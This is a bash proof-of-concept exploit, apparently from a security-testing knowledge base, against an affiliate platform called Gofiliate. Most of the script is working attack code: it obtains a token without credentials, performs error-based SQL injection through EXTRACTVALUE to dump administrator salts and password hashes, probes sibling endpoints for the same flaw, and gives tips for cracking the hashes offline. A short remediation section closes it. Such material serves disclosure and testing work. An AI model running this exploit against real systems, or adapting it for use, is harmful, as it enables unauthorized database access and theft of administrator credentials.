#!/usr/bin/env bash
# ─────────────────────────────────────────────────────────────────────────────
# Gofiliate：POST /admin/settings/permissions/affiliate-managers 的 JSON 字段 username
#             零校验、零转义拼接进 INSERT → 报错型 SQL 注入（MariaDB EXTRACTVALUE）
#
# 影响：一枚零凭据即可铸造的低权令牌（role_id=0）→ 任意标量子查询回显
#       可读 @@version / DATABASE() / 180 张表清单 / admin_roles_lookup /
#       admins（管理员 salt + 64 位口令哈希）/ admin_access_tokens（令牌台账）
#       ⇒ 等同非预期全库读取 + 管理员凭据离线破解面
#
# 定性边界：这是【读】能力，不要据此声称已取得管理员权限
#           （会话/权限那条线见 kb#29378，role_id 恒 0）
#
# 用法: bash gofiliate_affiliate_managers_username_query\ parameter\ validation.sh http://<IP>:8081
# 前置: 零真实凭据；curl -sk --noproxy '*' 直连源站
#       串行 >=4s/请求（MariaDB 1040 连接数争抢会造成假阴性），零并发
# ─────────────────────────────────────────────────────────────────────────────
set -u
H="${1:-http://127.0.0.1:8081}"; H="${H%/}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
C=(curl -sk --noproxy '*' -m 30 -A "$UA")
E="$H/admin/settings/permissions/affiliate-managers"
J='Content-Type: application/json'

echo '=== 0) 指纹 + DB 健康（先排除 1040 期间的假阴性） ==='
"${C[@]}" -D gf.hdr -o /dev/null "$H/"
grep -i '^x-powered-by' gf.hdr || echo '  [!] 无 X-Powered-By: Gofiliate，确认是否同族 / 是否打到前置层'
"${C[@]}" -o /dev/null -w '  GET /affiliate/settings/system-settings -> %{http_code} %{size_download}B\n' \
  "$H/affiliate/settings/system-settings"
echo '  判据：200 + 约 4.1KB ⇒ DB 通道健康；500 且含 Error 1040 ⇒ 停，等 DB 恢复再测'

echo
echo '=== 1) 零凭据取低权令牌（role_id=0） ==='
# 403 响应体是「双写」结构：第一段错误 JSON + 第二段真数据，取最后出现的 access_token
PROBE="queryparameter${RANDOM}$(date +%s)"
"${C[@]}" -o mint.body -w '  GET /affiliate/account/remote-login/<probe> -> %{http_code} %{size_download}B\n' \
  "$H/affiliate/account/remote-login/$PROBE"
TOK=$(python3 - <<'PY'
import re
b = open('mint.body', encoding='utf-8', errors='replace').read()
m = re.findall(r'"access_token"\s*:\s*"([^"]+)"', b)
print(m[-1] if m else '')
PY
)
[ -n "$TOK" ] || { echo '  [x] 未取到 access_token：目标不适用（或落在前置层）'; exit 1; }
echo '  access_token=<REDACTED>（Authorization 头放裸值，不加 Bearer）'

echo
echo '=== 2) 判据 A：单引号零转义 —— 1064 原文回显整条 INSERT 尾部 ==='
"${C[@]}" -X POST -H "$J" -H "Authorization: $TOK" \
  --data-binary "{\"username\":\"p239probe${RANDOM}'\",\"password\":\"Str0ng!Pass#2026\"}" \
  -o q0.out -w '  quote-test -> %{http_code} %{size_download}B\n' "$E"
grep -o 'Error 1064[^"]*' q0.out | head -c 500; echo
echo '  读法：near 片段里逐字出现你提交的 username，以及其后服务端拼进去的 salt 与明文口令'
echo '  陷阱：该端点正常调用同样 500（role 映射语句固定报错），所以【HTTP 状态码不能当判据】'
sleep 4

echo
echo '=== 3) 判据 B：报错注入读取器（EXTRACTVALUE，单次上限 32 字符） ==='
q() {
  local expr="$1" v
  "${C[@]}" -X POST -H "$J" -H "Authorization: $TOK" \
    --data-binary "{\"username\":\"x' AND EXTRACTVALUE(1,CONCAT(0x7e,${expr},0x7e)) AND '1'='1\",\"password\":\"Probe#1\"}" \
    -o q.out "$E"
  v=$(sed -n "s/.*XPATH syntax error: '~\(.*\)~'.*/\1/p" q.out)
  if [ -n "$v" ]; then echo "  ${expr}  =>  ${v}"; else echo "  ${expr}  =>  <EMPTY> $(head -c 180 q.out)"; fi
  sleep 4
}
q "@@version"                                                         # 例：10.11.19-MariaDB-0+deb12u1
q "(SELECT DATABASE())"                                               # 例：gofiliate
q "(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=DATABASE())"   # 例：180
q "(SELECT access_role_id FROM admin_roles_lookup WHERE admin_id=1)"  # 例：1（真实角色映射，可据此定位权限边界提升验证目标）
q "(SELECT salt FROM admins WHERE user_id=1)"                          # 凭据材料，落盘脱敏
q "(SELECT SUBSTR(password,1,15) FROM admins WHERE user_id=1)"         # 64 hex 哈希，分片读（偏移 1/16/31/46/61）
q "(SELECT SUBSTR(password,16,15) FROM admins WHERE user_id=1)"
q "(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='admins')"
q "(SELECT COUNT(*) FROM admin_access_tokens)"                         # 例：2383（令牌台账规模）

echo
echo '  长值一律 SUBSTR 分片（每片 <=30 字符，0x7e 标记占 2）；多列用 CONCAT(...,0x7c,...) 后分片'
echo '  GROUP_CONCAT(... SEPARATOR 0x7c) 会触发 1064 ⇒ 只能用默认逗号分隔'
echo '  MariaDB 10.11 仍保留 EXTRACTVALUE（已标 deprecated）；若被移除改用 UPDATEXML(1,CONCAT(...),1)'

echo
echo '=== 4) 阴性对照（证明不是「随便什么都 500」） ==='
"${C[@]}" -X POST -H "$J" \
  --data-binary "{\"username\":\"x' AND EXTRACTVALUE(1,CONCAT(0x7e,@@version,0x7e)) AND '1'='1\",\"password\":\"x\"}" \
  -o /dev/null -w '  去掉 Authorization -> %{http_code} %{size_download}B（期望 401/65B Account access token is no longer valid.）\n' "$E"
sleep 4

echo
echo '=== 5) 兄弟端点同族拼接（扩面时先探这一发） ==='
SB="{\"user_id\":\"173\",\"status\":\"NEW\",\"admin_id\":\"0'\"}"
"${C[@]}" -X POST -H "$J" -H "Authorization: $TOK" --data-binary "$SB" \
  -o /dev/null -w '  POST /admin/account/affiliate-status admin_id=0%s -> %{http_code} %{size_download}B\n' "'" \
  "$H/admin/account/affiliate-status"
echo '  期望 500 + Error 1064 原文 ⇒ 同一套字符串拼接模型，其它建表/改状态端点值得逐个试'

echo
echo '=== 6) 权限面横向佐证（同一 role_id=0 令牌；admin 只读路由缺角色校验） ==='
for p in /admin/account/manager-list /admin/settings/permissions /admin/settings/system-settings /admin/media/server; do
  "${C[@]}" -o "adm_$(echo "$p" | tr '/' '_').out" -w "  带令牌 $p -> %{http_code} %{size_download}B\n" \
    -H "Authorization: $TOK" "$H$p"
  "${C[@]}" -o /dev/null -w "  无令牌 $p -> %{http_code} %{size_download}B（期望 401/65B）\n" "$H$p"
  sleep 2
done
echo '  判据：带令牌 200（manager-list 约 2.3KB 回吐管理员 user_id/username、permissions 角色表、'
echo '        system-settings 全量配置、media/server brand 配置）；去掉 Authorization 立刻 401 ⇒ 阴阳对照成立'

cat <<'EOF'

=== 判据汇总 ===
注入成立：
  A. 单引号 → 500，且 Error 1064 的 near 片段里逐字出现提交值 + 服务端拼入的 salt/明文口令；
  B. username = x' AND EXTRACTVALUE(1,CONCAT(0x7e,@@version,0x7e)) AND '1'='1
     → 500，含 "Error 1105 (HY000): XPATH syntax error: '~<读到的值>~'"。
注入不成立（证伪）：
  同一 username 换普通值 → 200（或 400/41B "Validation error"），单引号 → 400 而非 500+1064/1105。

=== 常见失败原因 ===
1. 走了本机/平台 mitm 代理 → JSON 被改写或 TLS EOF：必须 curl -sk --noproxy '*'。
2. 打的是对外 CDN / 前端壳而不是源站 8081 → 全 404 或 SPA 壳。
3. MariaDB Error 1040（连接数满）期间 oracle 失真 → 先做第 0 步健康检查；间隔 >=4s。
4. token 加了 Bearer 前缀 → 401（本族只认裸值）；token 藏在 403 响应体第二段。
5. 缺 Content-Type: application/json → 被拒或走错解析分支。
6. EXTRACTVALUE 单次只回 32 字符 → 长值必须 SUBSTR 分片，别误判成「注入失败」。
7. payload 引号未配平 → 得到 1064 而非 1105，检查 x' AND ... AND '1'='1 的收尾。
8. 想堆叠 INSERT/SELECT → 实测仅 1064 且无 SLEEP 延迟，堆叠不可用；只能标量子查询外带。

=== 副作用与定性边界 ===
· 这是写端点：语法仍合法的长表达式可能真的插入 admins 行（见 kb#29378）。
  只读利用时把条件挂在 AND 后并用 EXTRACTVALUE 让语句在求值阶段报错终止；仍建议单次点读、别批量刷。
· 读到 admins.salt + password 属真实凭据材料，落盘/交付统一按 <REDACTED>，不要写进报告正文。
· admins.password 为 64 位 hex，方案已实测定案为 sha256(salt||明文)（无迭代、无 KDF）
  ⇒ 拿到本注入导出的 hash+salt 即可离线字典/规则穷举还原管理员明文口令。
· 本判据只支撑「任意库读取」；权限提升仍需另证（本族授权读 admin_roles_lookup，且无可写路由）。

=== 修复要点 ===
· username/password 全部改参数化（prepared statement），不要拼 SQL 字面量；
· 端点不应把 DB 原生错误透传给客户端（统一错误码 + 服务端日志）；
· 该接口的鉴权需真正校验管理员角色，而不是任何低权令牌即可调用；
· admins 口令改用 bcrypt/argon2 + per-user salt。
EOF